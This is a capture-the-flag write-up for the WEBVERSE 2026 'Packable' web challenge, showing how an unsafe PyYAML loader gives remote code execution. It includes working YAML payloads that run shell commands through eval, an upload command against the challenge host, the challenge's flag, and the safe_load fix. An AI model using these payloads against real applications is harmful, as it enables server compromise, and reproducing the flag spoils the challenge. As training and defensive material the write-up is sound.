# Packable — Insecure YAML Deserialization to RCE

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Insecure YAML Deserialization  
**Technology:** Python / PyYAML  
**Impact:** Remote Code Execution (RCE)  
**Flag:** `WEBVERSE{1e90aad2190a8f59c111798becbc73ec}`

---

## 1. Challenge Overview

Packable is an arcade controller profile management application called PAC-JACK.

The application allows users to import `.yml` controller profiles and rebuild their key bindings.

An imported profile contains information such as:

- Profile name
- Controller scheme
- Button mappings

The application also saves reconstructed profiles inside a publicly accessible `/replays/` directory.

The objective was to investigate how uploaded YAML files were processed and determine whether malicious YAML content could execute code on the server.

## 2. Reconnaissance

I started by examining the profile import functionality.

A normal YAML profile looked like this:

```yaml
name: my-arcade-stick
scheme: 8-way
buttons:
  up: KeyW
  down: KeyS
  left: KeyA
  right: KeyD
  chomp: Space
```

Uploading a valid profile succeeded, and the application generated a reconstructed profile under:

```text
/replays/
```

Since YAML supports advanced object construction features, I decided to investigate whether the backend used an unsafe YAML parser.

## 3. Identifying Insecure YAML Deserialization

I tested YAML-specific Python object tags.

In particular, I investigated:

```yaml
!!python/object/apply
```

This tag can invoke Python callables when processed by an unsafe PyYAML loader.

To verify the behavior, I used Python's `eval()` through a YAML tag.

The following payload executed the `id` command:

```yaml
name: !!python/object/apply:eval ["__import__('os').popen('id').read()"]
scheme: x
buttons:
  up: KeyW
```

After uploading the profile, the application displayed the command output in the reconstructed profile name:

```text
uid=1100(packable) gid=1100(packable) groups=1100(packable)
```

This confirmed that the YAML parser was executing attacker-controlled Python expressions.

## 4. Exploitation — Remote Code Execution

With code execution confirmed, I modified the payload to read the challenge flag.

### Malicious YAML Profile

I created a file named `p.yml`:

```yaml
name: !!python/object/apply:eval ["__import__('os').popen('cat /flag.txt').read()"]
scheme: x
buttons:
  up: KeyW
```

The payload performs the following operations:

1. Imports Python's `os` module.
2. Executes the `cat /flag.txt` system command.
3. Reads the command output.
4. Returns the output as the YAML profile name.

### Uploading the Payload

I uploaded the malicious profile:

```bash
curl -F "profile=@p.yml" \
"https://18288c95-8469-packable-0d7bb.mystery-challenges.webverselabs-pro.com/import"
```

The application processed the YAML payload and returned the command output as the rebuilt profile name.

## 5. Retrieving the Flag

The response revealed:

```text
WEBVERSE{1e90aad2190a8f59c111798becbc73ec}
```

## 6. Root Cause

The vulnerability occurred because the application used an unsafe YAML loading function to process user-controlled YAML files.

A vulnerable implementation may resemble:

```python
import yaml

profile = yaml.load(uploaded_file, Loader=yaml.UnsafeLoader)
```

Unsafe YAML loading allows special Python-specific tags to construct objects and invoke callables during parsing.

Consequently, a malicious YAML file can execute arbitrary Python code.

## 7. Recommended Fix

Use `yaml.safe_load()` when parsing untrusted YAML:

```python
import yaml

profile = yaml.safe_load(uploaded_file)
```

Additional security recommendations:

- Never use `yaml.unsafe_load()` on untrusted input.
- Validate the structure and types of imported profiles.
- Restrict accepted YAML fields to an explicit schema.
- Limit upload size and parsing resources.
- Store uploaded files outside publicly accessible directories unless required.

## 8. Key Takeaway

This challenge demonstrated how insecure YAML deserialization can escalate into Remote Code Execution.

YAML files may look like simple configuration files, but unsafe parsing can turn them into executable input.

**Always use safe YAML loading functions when processing untrusted files.**

---

**Flag:** `WEBVERSE{1e90aad2190a8f59c111798becbc73ec}`
